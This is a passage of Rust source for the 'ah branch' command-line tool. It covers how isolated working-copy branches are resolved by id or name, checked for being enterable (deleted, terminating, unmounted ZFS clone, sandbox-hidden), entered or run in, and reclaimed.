    Unknown { hint_remote: bool },
    /// Several branches carry this name (defensive: the live-name index makes it
    /// impossible to create, but a hand-edited database could).
    Ambiguous { ids: Vec<String> },
    /// The branch existed and was reclaimed.
    Deleted { at: String },
    /// The ledger says every resource this branch owned is gone.
    Reclaimed,
    /// A delete is in flight.
    Terminating { provider: String, identity: String },
    /// The ledger holds the branch but no locator was ever recorded for it.
    Unrecorded { resources: Vec<ResourceIntent> },
    /// The recorded working copy is not there.
    Missing { path: PathBuf, hint: String },
    /// The sandbox this process runs in hides the working copy.
    Hidden { path: PathBuf },
    /// The working copy is isolated by interposing on the *processes* the
    /// provider knows about, so a path is not enough to enter it.
    Interposed { path: PathBuf },
}

impl UnenterableBranch {
    /// The diagnostic, naming the branch as the user named it.
    fn message(&self, arg: &str, label: Option<&str>) -> String {
        let named = label.unwrap_or(arg);
        match self {
            UnenterableBranch::Unknown { hint_remote } => {
                let mut message = format!(
                    "no branch '{arg}' on this host — run `ah branch list` to see this host's \
                     branches (ids and names)"
                );
                if *hint_remote {
                    message.push_str(
                        "; a REST target is configured, but `ah branch exec` and \
                         `ah branch enter` only enter branches created on this host",
                    );
                }
                message
            }
            UnenterableBranch::Ambiguous { ids } => format!(
                "branch name '{arg}' matches {} branches ({}); pass a branch id",
                ids.len(),
                ids.join(", ")
            ),
            UnenterableBranch::Deleted { at } => {
                format!("branch '{named}' was deleted at {at}; it has no working copy to enter")
            }
            UnenterableBranch::Reclaimed => format!(
                "branch '{named}' has been reclaimed: all of its resources are terminated \
                 (see `ah branch show {arg}`)"
            ),
            UnenterableBranch::Terminating { provider, identity } => format!(
                "branch '{named}' is being deleted: its {provider} resource {identity} is \
                 terminating; finish with `ah branch delete {arg}`"
            ),
            UnenterableBranch::Unrecorded { resources } => {
                let mut message = format!(
                    "branch '{named}' has no recorded working copy (it was created before \
                     branches recorded their path, or its create was interrupted)"
                );
                if !resources.is_empty() {
                    message.push_str("; it owns:");
                    for resource in resources {
                        message.push('\n');
                        message.push_str(&intent_line(resource));
                    }
                }
                message.push_str(&format!("\nremove it with `ah branch delete {arg}`"));
                message
            }
            UnenterableBranch::Hidden { path } => format!(
                "this sandbox hides the working copy of branch '{named}' at {}; run the command \
                 outside the sandbox",
                path.display()
            ),
            UnenterableBranch::Missing { path, hint } => format!(
                "branch '{named}' working copy {} does not exist ({hint})",
                path.display()
            ),
            UnenterableBranch::Interposed { path } => format!(
                "branch '{named}' isolates by process interposition: its working copy is the \
                 source path {} itself, and only processes bound to the branch see it. Its \
                 record names no interpose binding (it was created before branches recorded \
                 one), so `ah branch exec` cannot bind to it and a plain process there would \
                 modify the source — delete it with `ah branch delete {arg}` and create a new one",
                path.display()
            ),
        }
    }
}

/// A branch that can be entered, plus whether the resource ledger also knows it
/// (which decides whether entering should bump the ledger's activity clock).
#[derive(Debug)]
struct EnterableBranch {
    workspace: BranchWorkspace,
    has_ledger_row: bool,
}

impl EnterableBranch {
    /// How to present this branch's working copy to the command.
    fn view(&self) -> Result<BranchView> {
        if let Some((endpoint, daemon_branch_id)) = self.workspace.interpose_binding() {
            return Ok(BranchView::Interposed(
                crate::branch_context::InterposeView {
                    source_path: PathBuf::from(&self.workspace.source_path),
                    upper_path: PathBuf::from(&self.workspace.exec_path),
                    endpoint: PathBuf::from(endpoint),
                    daemon_branch_id: daemon_branch_id.to_string(),
                },
            ));
        }
        crate::branch_context::plan_recorded_workspace_branch_view(
            Path::new(&self.workspace.exec_path),
            Path::new(&self.workspace.source_path),
            &self.workspace.provider,
            self.workspace.workspace_root.as_deref().map(Path::new),
        )
    }
}

/// Pick the row a `--name` refers to, or say why it cannot be picked.
///
/// Pure, so the ambiguity and tombstone rules are testable without a database.
fn pick_by_name(
    rows: &[BranchWorkspace],
) -> std::result::Result<BranchWorkspace, UnenterableBranch> {
    let live: Vec<&BranchWorkspace> = rows.iter().filter(|row| row.is_live()).collect();
    match live.as_slice() {
        [one] => Ok((*one).clone()),
        [] => match rows.iter().find(|row| row.deleted_at.is_some()) {
            // Newest first, so the most recent life of this name is reported.
            Some(tombstone) => Err(UnenterableBranch::Deleted {
                at: tombstone.deleted_at.clone().unwrap_or_default(),
            }),
            None => Err(UnenterableBranch::Unknown { hint_remote: false }),
        },
        many => Err(UnenterableBranch::Ambiguous {
            ids: many.iter().map(|row| row.branch_id.clone()).collect(),
        }),
    }
}

/// Resolve a branch argument to a working copy we can run in.
///
/// Ids are tried before names so a branch can always be addressed
/// unambiguously, which is also why [`validate_branch_name`] refuses
/// id-shaped names.
async fn resolve_enterable_branch(
    catalog: &BranchWorkspaceStore<'_>,
    intents: &ResourceIntentStore,
    arg: &str,
    remote_target_configured: bool,
) -> Result<EnterableBranch> {
    let resolved = match catalog.get(arg).await.with_context(|| {
        format!("Failed to look up branch '{arg}' in this host's branch catalog")
    })? {
        Some(row) => Ok(row),
        None => {
            let by_name = catalog.find_by_name(arg).await.with_context(|| {
                format!("Failed to look up branch name '{arg}' in this host's branch catalog")
            })?;
            pick_by_name(&by_name)
        }
    };

    let workspace = match resolved {
        Ok(workspace) => workspace,
        Err(UnenterableBranch::Unknown { .. }) => {
            // The ledger may still own the branch, from before locators were
            // recorded (or from an interrupted create). Saying so — and naming
            // what it owns — is what makes the id actionable.
            let resources = ledger_branch_resources(intents, arg).await.unwrap_or_default();
            let reason = if resources.is_empty() && !intents.branch_exists(arg).await? {
                UnenterableBranch::Unknown {
                    hint_remote: remote_target_configured,
                }
            } else {
                UnenterableBranch::Unrecorded { resources }
            };
            bail!("{}", reason.message(arg, None));
        }
        Err(reason) => bail!("{}", reason.message(arg, None)),
    };

    let label = workspace.label();
    let has_ledger_row = intents.branch_exists(&workspace.branch_id).await.with_context(|| {
        format!(
            "Failed to look up branch {} in the local resource-intent ledger",
            workspace.branch_id
        )
    })?;
    let resources = if has_ledger_row {
        ledger_branch_resources(intents, &workspace.branch_id).await?
    } else {
        Vec::new()
    };

    if let Some(reason) = unenterable_reason(&workspace, &resources) {
        bail!("{}", reason.message(arg, Some(&label)));
    }

    Ok(EnterableBranch {
        workspace,
        has_ledger_row,
    })
}

/// Every reason a recorded working copy still cannot be entered, in the order a
/// user would want to hear them: the branch's lifecycle first, then whether the
/// directory is actually usable.
fn unenterable_reason(
    workspace: &BranchWorkspace,
    resources: &[ResourceIntent],
) -> Option<UnenterableBranch> {
    if let Some(at) = &workspace.deleted_at {
        return Some(UnenterableBranch::Deleted { at: at.clone() });
    }
    if let Some(terminating) =
        resources.iter().find(|intent| intent.state == ResourceIntentState::Terminating)
    {
        return Some(UnenterableBranch::Terminating {
            provider: terminating.provider.as_db_str().to_string(),
            identity: terminating
                .resource_identity
                .clone()
                .unwrap_or_else(|| terminating.planned_name.clone()),
        });
    }
    if !resources.is_empty()
        && resources.iter().all(|intent| {
            matches!(
                intent.state,
                ResourceIntentState::Terminated | ResourceIntentState::Failed
            )
        })
    {
        return Some(UnenterableBranch::Reclaimed);
    }

    // An interposing provider's "working copy" IS the source path: the branch is
    // visible only to processes the provider has bound into its view. A launcher
    // that binds nothing would therefore write straight into the source.
    //
    // A branch that never claimed to isolate anything is a different thing and
    // is allowed: an in-place working copy, or a branch created with snapshots
    // disabled (`provider = none`), is the source path by definition, and the
    // user asked for exactly that.
    let uninsulated_by_design = matches!(workspace.working_copy.as_str(), "in_place" | "in-place")
        || workspace.provider == "none";
    // A branch whose record names its interpose binding is entered by binding
    // to it ([`crate::branch_interpose`]); interposition is never inferred
    // from the paths, and a record without a binding is never entered as one.
    if workspace.interpose_binding().is_some() {
        return None;
    }
    if !uninsulated_by_design && workspace.exec_path == workspace.source_path {
        return Some(UnenterableBranch::Interposed {
            path: PathBuf::from(&workspace.exec_path),
        });
    }

    let exec_path = PathBuf::from(&workspace.exec_path);
    if hidden_by_sandbox(
        &workspace.provider,
        &exec_path,
        ah_local_db::daemon_db_key::process_runs_in_agent_sandbox(),
    ) {
        return Some(UnenterableBranch::Hidden { path: exec_path });
    }
    if !exec_path.is_dir() {
        return Some(UnenterableBranch::Missing {
            hint: missing_working_copy_hint(&workspace.provider),
            path: exec_path,
        });
    }
    None
}

/// Whether a sandbox hides the working copy at `path`: it covers other
/// branches' Btrfs copies with an empty directory, which must not be entered as
/// if it were the branch.
fn hidden_by_sandbox(provider: &str, path: &Path, in_sandbox: bool) -> bool {
    in_sandbox
        && provider == "btrfs"
        && std::fs::read_dir(path).map_or(true, |mut entries| entries.next().is_none())
}

/// What most likely happened to a recorded working copy that is not there.
fn missing_working_copy_hint(provider: &str) -> String {
    match provider {
        "zfs" => "the ZFS clone is not mounted — `ah branch delete` it and create a new branch"
            .to_string(),
        "btrfs" => "the Btrfs subvolume was removed outside `ah`".to_string(),
        "agentharborfs" => {
            "the AgentHarborFS mount is not up — start it, or delete the branch".to_string()
        }
        "git" => "the git worktree was removed outside `ah`".to_string(),
        _ => "the directory was removed outside `ah`".to_string(),
    }
}

/// Whether a ZFS branch's clone is actually mounted where the recorded path
/// claims it is.
#[cfg(feature = "zfs")]
///
/// Pure in its lookup so the rule can be tested without a pool. An unmounted
/// clone whose workspace relative path is empty leaves the recorded `exec_path`
/// as a real but **empty** directory under `/tmp`, which is exactly the case a
/// plain `is_dir()` check cannot catch: the command would run unisolated in an
/// empty directory and report success.
fn zfs_view_is_mounted(
    exec_path: &Path,
    clone_dataset: &str,
    lookup: impl Fn(&str) -> Result<Option<PathBuf>>,
) -> Result<bool> {
    match lookup(clone_dataset)? {
        Some(mountpoint) => Ok(exec_path.starts_with(&mountpoint)),
        None => Ok(false),
    }
}

/// The active ZFS clone dataset a branch owns, if any.
#[cfg(feature = "zfs")]
fn zfs_clone_dataset(resources: &[ResourceIntent]) -> Option<String> {
    resources
        .iter()
        .filter(|intent| intent.provider == LedgerProvider::Zfs)
        .filter(|intent| {
            matches!(
                intent.state,
                ResourceIntentState::Creating | ResourceIntentState::Running
            )
        })
        .find_map(|intent| intent.resource_identity.clone())
}

/// Refuse a `--name` that a live branch already holds, naming the holder.
///
/// Advisory only: the partial unique index on live names is the real guarantee,
/// and [`BranchWorkspaceStore::record`] reports the race. This check exists so
/// the common case fails *before* a workspace is allocated rather than after.
async fn ensure_branch_name_available(name: &str) -> Result<()> {
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let catalog = BranchWorkspaceStore::new(db.pool());
    let existing = catalog
        .find_live_by_name(name)
        .await
        .with_context(|| format!("Failed to check whether branch name '{name}' is in use"))?;
    if let Some(holder) = existing {
        bail!(
            "branch name '{name}' is already used by {} (working copy {}); \
             delete that branch or pick another name",
            holder.branch_id,
            holder.exec_path
        );
    }
    Ok(())
}

/// Record the locator for a freshly created branch.
/// Where a branch came from: the branch it was created inside and the
/// session that created it (WA3b D1).
#[derive(Clone, Copy, Default)]
struct BranchGenesis<'a> {
    parent_branch_id: Option<&'a str>,
    created_by_session: Option<&'a str>,
}

async fn record_branch_workspace(
    branch_id: &str,
    name: Option<&str>,
    source_dir: &Path,
    workspace_root: &Path,
    output: &WorkspacePrepareOutput,
    genesis: BranchGenesis<'_>,
) -> Result<()> {
    let source_path = absolute_utf8_path(source_dir, "--cwd")?;
    let workspace_root = absolute_utf8_path(workspace_root, "workspace root")?;
    let exec_path = absolute_utf8_path(&output.exec_path, "the prepared workspace path")?;
    // The binding of an interpose branch, which only bound processes see
    // (`specs/CLI/snapshot.md` § `ah branch exec`): `exec` binds to it by
    // what is recorded here, not by comparing paths.
    let interpose = match &output.interpose {
        Some(binding) => Some((
            absolute_utf8_path(&binding.endpoint, "the AgentHarborFS daemon endpoint")?,
            binding.branch_id.clone(),
        )),
        None => None,
    };
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let catalog = BranchWorkspaceStore::new(db.pool());
    catalog
        .record(&NewBranchWorkspace {
            branch_id,
            name,
            exec_path: &exec_path,
            source_path: &source_path,
            workspace_root: Some(&workspace_root),
            provider: &output.provider,
            working_copy: &output.working_copy,
            cleanup_token: output.cleanup_token.as_deref().filter(|token| !token.is_empty()),
            task_branch: output.task_branch.as_deref(),
            parent_branch_id: genesis.parent_branch_id,
            created_by_session: genesis.created_by_session,
            interpose: interpose
                .as_ref()
                .map(|(endpoint, branch)| (endpoint.as_str(), branch.as_str())),
        })
        .await
        .map_err(anyhow::Error::from)
        .with_context(|| format!("Failed to record the working copy of branch {branch_id}"))?;
    // The ledger obligation, when the provider holds one, already carries
    // the parent: it was committed with it, before allocation.
    Ok(())
}

/// Absolutize a path and refuse a non-UTF-8 one.
///
/// The locator is stored as text and handed to a shell as `$AH_BRANCH_PATH`, so
/// a path that cannot round-trip through UTF-8 has to be refused rather than
/// silently lossily converted into a path that names a different directory.
fn absolute_utf8_path(path: &Path, what: &str) -> Result<String> {
    let absolute = std::path::absolute(path).with_context(|| {
        format!(
            "cannot resolve {what} {} to an absolute path",
            path.display()
        )
    })?;
    absolute.to_str().map(str::to_string).ok_or_else(|| {
        anyhow::anyhow!(
            "{what} {} is not valid UTF-8; `ah branch` records and exports working-copy \
             paths as text",
            absolute.display()
        )
    })
}

/// Refuse `--json` for the commands that hand stdout to someone else's program.
fn refuse_json(json: bool, verb: &str) -> Result<()> {
    if json {
        bail!(
            "`ah branch {verb}` does not take --json: the command it runs owns stdout. \
             Pass any flags for that command after `--`."
        );
    }
    Ok(())
}

/// Note that the branch was just used, then hand the process over to `argv`.
///
/// Activity is recorded before the launch and is best-effort: an exec *is*
/// activity for the abandonment sweep (`Task-Resource-Management.md` §6), but a
/// database that will not accept the note is no reason to refuse to run the
/// user's command.
async fn launch_in_branch(
    ctx: BranchContext<'_>,
    view: &BranchView,
    exec_cwd: &Path,
    argv: &[std::ffi::OsString],
) -> Result<()> {
    match run_in_branch(&ctx, view, exec_cwd, argv).await {
        Ok(never) => match never {},
        Err(error) => match error.downcast::<SpawnFailure>() {
            // The command could not be started. Report it the way a shell does
            // — naming the program and exiting 127/126 — so a script can tell
            // "no such command" from "the command ran and failed".
            Ok(failure) => {
                let code = failure.code;
                let _ = writeln!(
                    io::stderr(),
                    "ah branch: {failure} in branch {} ({})",
                    ctx.branch_id,
                    view.visible_path().display()
                );
                std::process::exit(code);
            }
            Err(error) => Err(error),
        },
    }
}

/// Mark a branch as just entered in both places that track branch activity.
async fn note_branch_activity(
    catalog: &BranchWorkspaceStore<'_>,
    intents: &ResourceIntentStore,
    branch: &EnterableBranch,
) {
    if let Err(error) = catalog.touch_entered(&branch.workspace.branch_id).await {
        tracing::warn!(
            target: "ah::branch",
            branch = %branch.workspace.branch_id,
            error = %error,
            "could not record that the branch was entered"
        );
    }
    if branch.has_ledger_row {
        if let Err(error) = intents.touch_branch_activity(&branch.workspace.branch_id).await {
            tracing::warn!(
                target: "ah::branch",
                branch = %branch.workspace.branch_id,
                error = %error,
                "could not refresh the branch's last-activity timestamp"
            );
        }
    }
}

/// Resolve `arg`, note the activity, and build the launch inputs.
///
/// Shared by `exec`, `enter` and bare `ah branch` so the three cannot disagree
/// about which branches are enterable or what the branch context contains.
async fn prepare_branch_launch(
    config: &Config,
    arg: &str,
) -> Result<(BranchWorkspace, BranchView)> {
    let remote_target_configured = !targets_local_ledger(&RestTargetArgs::default(), config);
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let catalog = BranchWorkspaceStore::new(db.pool());
    let intents = ResourceIntentStore::new(db.pool());
    let branch =
        resolve_enterable_branch(&catalog, &intents, arg, remote_target_configured).await?;
    refuse_outside_enclosing_subtree(&catalog, &branch.workspace.branch_id, "exec", true).await?;

    // A ZFS branch's recorded path can exist as a bare directory while the clone
    // that gives it content is unmounted; running there would be unisolated.
    #[cfg(feature = "zfs")]
    if branch.workspace.provider == "zfs" && branch.has_ledger_row {
        let resources = ledger_branch_resources(&intents, &branch.workspace.branch_id).await?;
        if let Some(clone) = zfs_clone_dataset(&resources) {
            let mounted =
                zfs_view_is_mounted(Path::new(&branch.workspace.exec_path), &clone, |dataset| {
                    ah_fs_snapshots::ZfsProvider::mounted_dataset_mountpoint(dataset)
                        .map_err(anyhow::Error::from)
                })?;
            if !mounted {
                bail!(
                    "branch '{}' working copy {} is not backed by a mounted clone: ZFS dataset \
                     {clone} is not mounted, so running there would not be isolated from the \
                     source. Delete the branch and create a new one",
                    branch.workspace.label(),
                    branch.workspace.exec_path
                );
            }
        }
    }

    note_branch_activity(&catalog, &intents, &branch).await;
    let view = branch.view()?;
    // Nothing must hold the database open across the launch: the process is
    // about to be replaced by the command (or to wait for it for hours). The
    // borrow of `db` ends here, which is what lets `close` consume it.
    let workspace = branch.workspace;
    db.close().await;
    Ok((workspace, view))
}

/// Attach **this process** to an existing branch, and answer where its working
/// copy is visible.
///
/// `--branch <id>` on an agent launcher (M8's first deliverable). It is the
/// same resolution `ah branch exec`, `ah branch enter` and bare `ah branch`
/// take — [`prepare_branch_launch`], whose own documentation says it is shared
/// "so the three cannot disagree about which branches are enterable or what the
/// branch context contains" — and now four commands rather than three.
///
/// What it does *not* do is replace the process the way
/// [`launch_in_branch`] does, because a launcher has work of its own to do
/// first. It exports the branch context into this process instead, which is
/// how every layer below already learns "we are inside a branch":
/// `ah agent sandbox` reads `AH_BRANCH_PATH` and runs the agent directly in the
/// view rather than preparing a second nested workspace, and
/// `AgentStartArgs::is_already_isolated_workspace` reads the same variable to
/// skip workspace preparation — each after confirming, by inode, that the path
/// it names really is the branch's working copy.
///
/// What is returned is the branch's view: where its working copy is
/// **visible** (the workspace root) and, for a `cow-overlay`
/// clone, the provider path it is bound from. The launcher enters that view
/// itself (`AgentStartArgs::settle_launch_workspace`), the way
/// `ah branch exec <BRANCH> -- ah <agent>` would, so the agent sees the branch
/// at the repository's own path — `specs/FS-Snapshots/FS-Snapshots-Overview.md`:
/// "mount/bind so the agent sees the workspace at the original repo path".
/// Both paths are exported (`AH_BRANCH_PATH` and `AH_BRANCH_EXEC_PATH`), so
/// anything that needs to know the difference can.
pub async fn attach_to_branch(branch: &str) -> Result<AttachedBranch> {
    let config_result = crate::config::load_config(None, None, None)
        .context("Failed to load configuration to resolve --branch")?;
    let (workspace, view) = prepare_branch_launch(&config_result.config, branch).await?;
    let ctx = BranchContext {
        branch_id: &workspace.branch_id,
        branch_path: Some(view.visible_path()),
        provider_exec_path: Some(view.provider_path()),
        provider: &workspace.provider,
        task_id: workspace.task_branch.as_deref(),
    };
    // `ah` is still single-threaded with respect to the environment here — this
    // runs before credentials, workspace preparation or any child spawn, which
    // is also the only point at which exporting is useful.
    crate::branch_context::export_branch_env(&ctx);
    Ok(AttachedBranch {
        branch_id: workspace.branch_id.clone(),
        working_directory: view.working_directory(Path::new(&workspace.exec_path))?,
        view,
    })
}

/// A branch a launcher attached to with `--branch`.
#[derive(Debug, Clone)]
pub struct AttachedBranch {
    /// The branch id, exported as `AH_BRANCH_ID`.
    pub branch_id: String,
    /// The recorded launch cwd, mapped into the visible workspace.
    pub working_directory: PathBuf,
    /// How the branch's working copy is presented.
    pub view: BranchView,
}

impl BranchExecArgs {
    /// Run CMD in the branch's working copy and exit with CMD's status.
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        refuse_json(json, "exec")?;
        let (workspace, view) = prepare_branch_launch(config, &self.branch).await?;
        let ctx = BranchContext {
            branch_id: &workspace.branch_id,
            branch_path: Some(view.visible_path()),
            provider_exec_path: Some(view.provider_path()),
            provider: &workspace.provider,
            task_id: workspace.task_branch.as_deref(),
        };
        launch_in_branch(ctx, &view, Path::new(&workspace.exec_path), &self.command).await
    }
}

impl BranchEnterArgs {
    /// Enter the branch: run CMD, or the user's `$SHELL`, in its working copy.
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        refuse_json(json, "enter")?;
        let (workspace, view) = prepare_branch_launch(config, &self.branch).await?;
        enter_branch(&workspace, &view, self.command).await
    }
}

/// Shared tail of `enter` and bare `ah branch`: default the command to the
/// user's shell, announce the branch when a human is watching, and launch.
async fn enter_branch(
    workspace: &BranchWorkspace,
    view: &BranchView,
    command: Vec<std::ffi::OsString>,
) -> Result<()> {
    let defaulted = command.is_empty();
    let argv = if defaulted {
        default_interactive_shell()
    } else {
        command
    };
    // Only when a human is there to read it, and only on stderr: a piped
    // `ah branch enter b -- cmd` must produce exactly the command's output.
    if defaulted && io::stdin().is_terminal() && io::stderr().is_terminal() {
        let _ = writeln!(
            io::stderr(),
            "ah: entering branch {} at {} — exit the shell to leave",
            workspace.label(),
            view.visible_path().display()
        );
    }
    let ctx = BranchContext {
        branch_id: &workspace.branch_id,
        branch_path: Some(view.visible_path()),
        provider_exec_path: Some(view.provider_path()),
        provider: &workspace.provider,
        task_id: workspace.task_branch.as_deref(),
    };
    launch_in_branch(ctx, view, Path::new(&workspace.exec_path), &argv).await
}

/// Bare `ah branch`: pick one of this host's branches and enter it.
async fn enter_selected_branch(config: &Config, json: bool) -> Result<()> {
    if json {
        bail!(
            "`ah branch` with no subcommand enters a branch interactively and has no JSON \
             output; use `ah branch list --json`"
        );
    }
    if !(io::stdin().is_terminal() && io::stdout().is_terminal()) {
        bail!(
            "`ah branch` with no subcommand picks a branch interactively and needs a terminal; \
             run `ah branch list`, then `ah branch enter <BRANCH>`"
        );
    }

    let live = {
        let db = crate::agent::branch::open_branch_intent_db().await?;
        let catalog = BranchWorkspaceStore::new(db.pool());
        let live = catalog.list_live().await.context("Failed to list this host's branches")?;
        db.close().await;
        live
    };
    if live.is_empty() {
        bail!("no local branches — create one with `ah branch create --name <NAME>`");
    }

    let items: Vec<crate::agent::fuzzy_select::FuzzySelectItem> = live
        .iter()
        .map(|row| crate::agent::fuzzy_select::FuzzySelectItem {
            id: row.branch_id.clone(),
            label: row.name.clone().unwrap_or_else(|| row.branch_id.clone()),
            detail: Some(format!(
                "{} · {} · {}",
                row.branch_id, row.provider, row.exec_path
            )),
        })
        .collect();
    let Some(selected) = crate::agent::fuzzy_select::fuzzy_select("Enter branch", items)? else {
        // Cancelling a picker is not a failure.
        return Ok(());
    };

    let (workspace, view) = prepare_branch_launch(config, &selected.id).await?;
    enter_branch(&workspace, &view, Vec::new()).await
}

impl RestBranchShowArgs {
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        if targets_local_ledger(&self.rest, config) {
            return self.run_local(json).await;
        }
        self.run_remote(config, json).await
    }

    /// REST path: `GET /api/v1/branches/{id}`. Unchanged.
    async fn run_remote(self, config: &Config, json: bool) -> Result<()> {
        let target = self.rest.client(config)?;
        let response = target.rest_client().get_agentharborfs_branch(&self.branch_id).await?;
        if json {
            print_json(&response)
        } else {
            write_stdout_line(format!("{} {}", response.id, response.workspace_path))
        }
    }

    /// Local path: resolve the id against the local resource-intent ledger and
    /// report the same facts the local `ah branch list` prints for that one
    /// branch. An id the ledger does not hold is an error, not an empty
    /// success — a lookup that prints nothing reads as "no problem".
    async fn run_local(self, json: bool) -> Result<()> {
        let db = crate::agent::branch::open_branch_intent_db().await?;
        let store = ResourceIntentStore::new(db.pool());
        let catalog = BranchWorkspaceStore::new(db.pool());
        // Accept the same handle `exec`/`enter`/`delete` accept.
        let (branch_id, workspace) = resolve_branch_ref(&catalog, &self.branch_id).await?;
        let listing = ledger_branch_listings(&store, DEFAULT_ABANDONED_AFTER_DAYS)
            .await?
            .into_iter()
            .find(|listing| listing.branch_id == branch_id);

        // Its place in the tree of genesis (WA3b D1).
        let tree = TreeFacts::of(&store, &catalog, workspace.as_ref(), &branch_id).await?;
        match (listing, workspace) {
            (Some(listing), workspace) => {
                let resources = ledger_branch_resources(&store, &branch_id).await?;
                if json {
                    let mut row =
                        branch_with_resources_json(&listing, &resources, workspace.as_ref());
                    tree.add_to_json(&mut row);
                    print_json(&row)
                } else {
                    write_branch_with_resources(&listing, &resources, workspace.as_ref())?;
                    tree.write_lines()
                }
            }
            // A branch whose provider records no ledger obligation still exists,
            // and `show` must report it rather than claim the host has never
            // heard of the id `ah branch list` just printed.
            (None, Some(workspace)) => {
                if json {
                    let mut row = catalog_only_branch_json(&workspace);
                    tree.add_to_json(&mut row);
                    print_json(&row)
                } else {
                    write_stdout_line(format!("  {} — no owned resources", workspace.branch_id))?;
                    write_stdout_line(workspace_line(&workspace))?;
                    tree.write_lines()
                }
            }
            (None, None) => bail!("{}", unknown_local_branch(&branch_id)),
        }
    }
}

impl RestBranchDeleteArgs {
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        if targets_local_ledger(&self.rest, config) {
            return self.run_local(json).await;
        }
        self.run_remote(config, json).await
    }

    /// REST path: `DELETE /api/v1/branches/{id}`. Unchanged.
    async fn run_remote(self, config: &Config, json: bool) -> Result<()> {
        let target = self.rest.client(config)?;
        let response = target.rest_client().delete_agentharborfs_branch(&self.branch_id).await?;
        if json {
            print_json(&response)
        } else {
            write_stdout_line(format!("deleted {}", response.id))
        }
    }

    /// Local path: discharge the branch's cleanup obligation through the **same**
    /// reclaim `ah branch rm` runs — [`cleanup_durable_zfs_branch`] for the
    /// durable ZFS closure plus [`reap_branch_closure`] across every other local
    /// provider, children before parents. There is deliberately no second
    /// teardown mechanism here, and no confirmation prompt: `delete <BRANCH_ID>`
    /// already names its target explicitly, exactly as the REST path does, and
    /// `specs/CLI/snapshot.md` gives it no `--yes`.
    ///
    /// An unknown id fails instead of reporting "no resources found", and a
    /// reclaim that fails — including the filed defect where ZFS refuses to
    /// destroy a clone that holds its own snapshots (`filesystem has children`)
    /// — fails with the branch named. The symptom this replaces was an exit 1
    /// with nothing on either stream, which reads as a no-op.
    async fn run_local(self, json: bool) -> Result<()> {
        reclaim_local_branch(&self.branch_id, json).await
    }
}

/// Reclaim a local branch named by id or live `--name`: the one teardown both
/// `ah branch delete` and `ah branch rm` run.
///
/// A branch the resource-intent ledger holds is reaped through its closure
/// ([`reap_ledger_branch`]); one it does not hold — a git worktree, a Btrfs
/// subvolume, an in-place branch — through the cleanup token recorded when it
/// was created ([`reclaim_catalog_only_branch`]). Either way the recorded
/// working copy is retired only after the reclaim succeeds. An unknown handle
/// fails naming `ah branch list`, and an already-deleted one says when.
async fn reclaim_local_branch(branch_ref: &str, json: bool) -> Result<()> {
    {
        let db = crate::agent::branch::open_branch_intent_db().await?;
        let store = ResourceIntentStore::new(db.pool());
        // `delete` accepts whatever `exec`/`enter` accept: the id, or the
        // `--name` the branch was created with. A user who can enter a branch by
        // name and cannot delete it by name has to go and look the id up.
        let (branch_id, recorded) = {
            let catalog = BranchWorkspaceStore::new(db.pool());
            let resolved = resolve_branch_ref(&catalog, branch_ref).await?;
            // Inside a branch only its strict descendants may be deleted:
            // the branch itself and anything above or beside it are refused.
            refuse_outside_enclosing_subtree(&catalog, &resolved.0, "delete", false).await?;
            resolved
        };

        let in_ledger = store.branch_exists(&branch_id).await.with_context(|| {
            format!("Failed to look up branch {branch_id} in the local resource-intent ledger")
        })?;
        if in_ledger {
            db.close().await;
            return reap_ledger_branch(&branch_id, json).await.map_err(|error| {
                let hint =
                    branch_in_use_hint(&error).map(|hint| format!(". {hint}")).unwrap_or_default();
                error.context(format!(
                    "Failed to delete branch {branch_id}: its local resources were not \
                     reclaimed, so the branch is still listed by `ah branch list`{hint}"
                ))
            });
        }

        // A branch with no ledger row still has a working copy to reclaim: the
        // git-worktree and Btrfs providers record their obligation in the
        // cleanup token rather than the ledger, so without this a
        // `ah branch create --fs-snapshots git` worktree could never be removed
        // through `ah branch delete`.
        db.close().await;
        match recorded {
            Some(workspace) if workspace.is_live() => {
                reclaim_catalog_only_branch(&workspace, json).await
            }
            Some(workspace) => bail!(
                "branch '{}' was already deleted at {}",
                workspace.label(),
                workspace.deleted_at.unwrap_or_default()
            ),
            None => bail!("{}", unknown_local_branch(&branch_id)),
        }
    }
}

/// What to do when a branch's workspace could not be destroyed because
/// something still uses it.
///
/// The usual holder is a session started in the branch: an empty-started
/// session waits for its next prompt indefinitely, keeping its clone mounted,
/// and ZFS then refuses the destroy with "dataset is busy" (observed
/// 2026-10-08). The raw cause names a dataset, not the session, so without this
/// the user is left to work out what is holding it.
fn branch_in_use_hint(error: &anyhow::Error) -> Option<&'static str> {
    let chain = format!("{error:#}");
    let busy = [
        "dataset is busy",
        "Device or resource busy",
        "target is busy",
    ]
    .iter()
    .any(|marker| chain.contains(marker));
    busy.then_some(
        "The branch's workspace is still in use, usually by a session started in \
         it that is still live: find it with `ah session list`, stop it with \
         `ah session stop <id>`, then delete the branch again",
    )
}

/// The working copy this host recorded for a live branch, named by id or live
/// `--name`, or `None` when it recorded none (an unknown handle, a deleted
/// branch). Lookup only: it neither enters the branch nor exports its context,
/// which is what lets a detaching launcher record where a `--branch` session
/// will run before the child that runs it exists.
pub async fn recorded_branch_workspace(branch: &str) -> Result<Option<BranchWorkspace>> {
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let catalog = BranchWorkspaceStore::new(db.pool());
    let (_, recorded) = resolve_branch_ref(&catalog, branch).await?;
    db.close().await;
    Ok(recorded.filter(BranchWorkspace::is_live))
}

/// Turn a branch id **or** a live `--name` into the id, plus whatever this host
/// recorded about it. Lookup only: liveness and enterability are
/// [`resolve_enterable_branch`]'s job, because `delete` must accept branches that
/// `exec` refuses.
async fn resolve_branch_ref(
    catalog: &BranchWorkspaceStore<'_>,
    arg: &str,
) -> Result<(String, Option<BranchWorkspace>)> {
    if let Some(row) = catalog
        .get(arg)
        .await
        .with_context(|| format!("Failed to look up branch '{arg}'"))?
    {
        return Ok((row.branch_id.clone(), Some(row)));
    }
    if let Some(row) = catalog
        .find_live_by_name(arg)
        .await
        .with_context(|| format!("Failed to look up branch name '{arg}'"))?
    {
        return Ok((row.branch_id.clone(), Some(row)));
    }
    Ok((arg.to_string(), None))
}

/// Reclaim a branch the ledger does not hold, through the same provider teardown
/// `ah agent workspace cleanup` runs, then retire its locator.
///
/// Reported in `rm`'s shape so a user sees the same thing whichever kind of
